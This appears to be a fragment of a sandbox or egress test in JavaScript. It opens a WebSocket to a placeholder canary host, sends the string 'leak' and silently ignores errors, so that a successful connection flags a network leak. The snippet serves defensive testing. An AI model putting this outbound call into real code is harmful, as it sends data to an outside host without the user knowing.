// WebSocket to the canary host (an HTTP upgrade request would be a hit).
try { const ws = new WebSocket('ws://__CANARY_HOST__/ws'); ws.onopen = () => ws.send('leak'); } catch (e) {}
